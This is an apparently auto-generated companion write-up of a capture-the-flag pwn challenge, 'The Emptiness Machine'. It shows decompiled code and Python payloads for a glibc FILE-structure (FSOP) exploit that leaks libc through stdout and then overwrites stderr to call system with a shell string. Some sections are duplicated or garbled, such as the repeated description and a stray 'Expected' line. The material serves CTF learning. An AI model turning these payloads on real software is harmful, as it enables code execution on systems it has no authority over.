# Synopsis

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-27478C4EAC018C9A`
> Repository: hackthebox/cyber-apocalypse-ctf-2026
> Original path: pwn/The Emptiness Machine/README.md
> Source: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/pwn/The%20Emptiness%20Machine/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** Cyber Apocalypse CTF 2026
**Difficulty:** 

## Description

The Emptiness Machine ​ 9th May 2026 ​ Prepared By: w3th4nds ​ Challenge Author(s): w3th4nds ​ Difficulty: Medium ​ Classification: Official

## Concept

The Emptiness Machine ​ 9th May 2026 ​ Prepared By: w3th4nds ​ Challenge Author(s): w3th4nds ​ Difficulty: Medium ​ Classification: Official

## Objective

Reproduce the documented solution for Synopsis and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Understanding of the FILE structure (_IO_FILE) internals in glibc
- Knowledge of FSOP (File Stream Oriented Programming) techniques
- Familiarity with _IO_wfile_jumps vtable hijacking in modern glibc

## Tools

python, gdb, checksec, file, ghidra

## Phases

### analysis: Disassembly

Using Ghidra, the decompiled main() function looks like this:

```c
undefined8 main(void)
{
  long lVar1;
  
  lVar1 = stdin;
  setbuf(lVar1,(char *)0x0);
  lVar1 = stdout;
  setbuf(lVar1,(char *)0x0);
  puts(
      "  ⠀⠀⣿⠲⠤⣀⡀\n"
      "  ⠀⣸⡏⠀⠀⠀⠉⠳⢄⡀\n"
      /* ... ASCII art truncated ... */
      "  ⠀⠀⠀⠀⠀⠀⠀⠛⠻⠿⣿⣿⣿⡿⠿⠿⠿⠿⠿⢿⣿⣿⠏\n"
      );
  printf(
      "[𝘚𝘶𝘣𝘥𝘶𝘦𝘥 𝘝𝘰𝘪𝘤𝘦]: 𝘓𝘦𝘵 𝘺𝘰𝘶 𝘤𝘶𝘵 𝘮𝘦 𝘰𝘱𝘦𝘯... "
      "𝘑𝘶𝘴𝘵 𝘵𝘰 𝘸𝘢𝘵𝘤𝘩 𝘮𝘦 𝘣𝘭𝘦𝘦𝘥..🩸🩸\n\nRin\'s interaction: "
  );
  lVar1 = stdout;
  __isoc99_scanf("%40s",lVar1);
  printf(
      "\n[𝘚𝘶𝘣𝘥𝘶𝘦𝘥 𝘝𝘰𝘪𝘤𝘦]: 𝘎𝘢𝘷𝘦 𝘶𝘱 𝘸𝘩𝘰 𝘐 𝘢𝘮 "
      "𝘧𝘰𝘳 𝘸𝘩𝘰 𝘺𝘰𝘶 𝘸𝘢𝘯𝘵𝘦𝘥 𝘮𝘦 𝘵𝘰 𝘣𝘦..\n\nRin\'s interaction: "
  );
  lVar1 = stderr;
  __isoc99_scanf("%224s",lVar1);
  return 0;
}
```

### analysis: Stage 1 — Leaking libc via stdout corruption

We send 32 bytes to the first scanf: This overwrites _flags to 0xfbad1887 and zeros out the read pointers. When the program prints the second prompt via printf, the corrupted stdout state causes an unintended read/flush that leaks 8 bytes of libc data. The leaked value is at a fixed offset from _IO_2_1_stdout_:

```python
payload = p64(0xfbad1887) + b'\x00' * 0x18
```

### analysis: Stage 1 — Leaking libc via stdout corruption (command 2)

We send 32 bytes to the first scanf: This overwrites _flags to 0xfbad1887 and zeros out the read pointers. When the program prints the second prompt via printf, the corrupted stdout state causes an unintended read/flush that leaks 8 bytes of libc data. The leaked value is at a fixed offset from _IO_2_1_stdout_:

```python
libc.address = u64(leak) - libc.sym._IO_2_1_stdout_ - 132
```

### analysis: Stage 2 — FSOP via stderr structure overwrite

We send 224 bytes to the second scanf, completely overwriting _IO_2_1_stderr_: Key points: _wide_data points to _IO_2_1_stderr_ - 0x48. In this region of libc, the bytes naturally form a valid-looking _IO_wide_data where _IO_buf_base is zero, ensuring _IO_wdoallocbuf does not return early. _wide_data->_wide_vtable is at _wide_data + 0xe0, which lands at _IO_2_1_stderr_ + 0x98 — exactly where we place _codecvt. By setting _codecvt = _IO_2_1_stderr_, the _wide_vtable points to our fake structure.

```python
pl  = p64(0x3b68733b40404040)       # _flags — embeds ";sh;" in the command string
pl += p64(0) * 4                    # zero out read/write base pointers
pl += p64(1)                        # _IO_write_ptr = 1
pl += p64(0) * 7                    # more zeroes up to _markers
pl += p64(libc.sym.system)          # _chain — will be interpreted as __doallocate in our fake vtable layout
pl += p64(0) * 3                    # _fileno, _flags2, _old_offset, _cur_column
pl += p64(libc.sym._IO_2_1_stderr_ - 0x10) + p64(0)   # _lock, _offset
pl += p64(libc.sym._IO_2_1_stderr_) + p64(libc.sym._IO_2_1_stderr_ - 0x48)  # _codecvt, _wide_data
pl += p64(0) * 6                    # padding to vtable
pl += p64(libc.sym._IO_wfile_jumps) # vtable — wide file jumps
```

**Expected:** return early.

## Source

- Repository: `hackthebox/cyber-apocalypse-ctf-2026`
- Path: `pwn/The Emptiness Machine/README.md`
- Commit: `9f0a3510866870cff3447ad1a21645c1c911d753`
- URL: https://github.com/hackthebox/cyber-apocalypse-ctf-2026/blob/9f0a3510866870cff3447ad1a21645c1c911d753/pwn/The%20Emptiness%20Machine/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
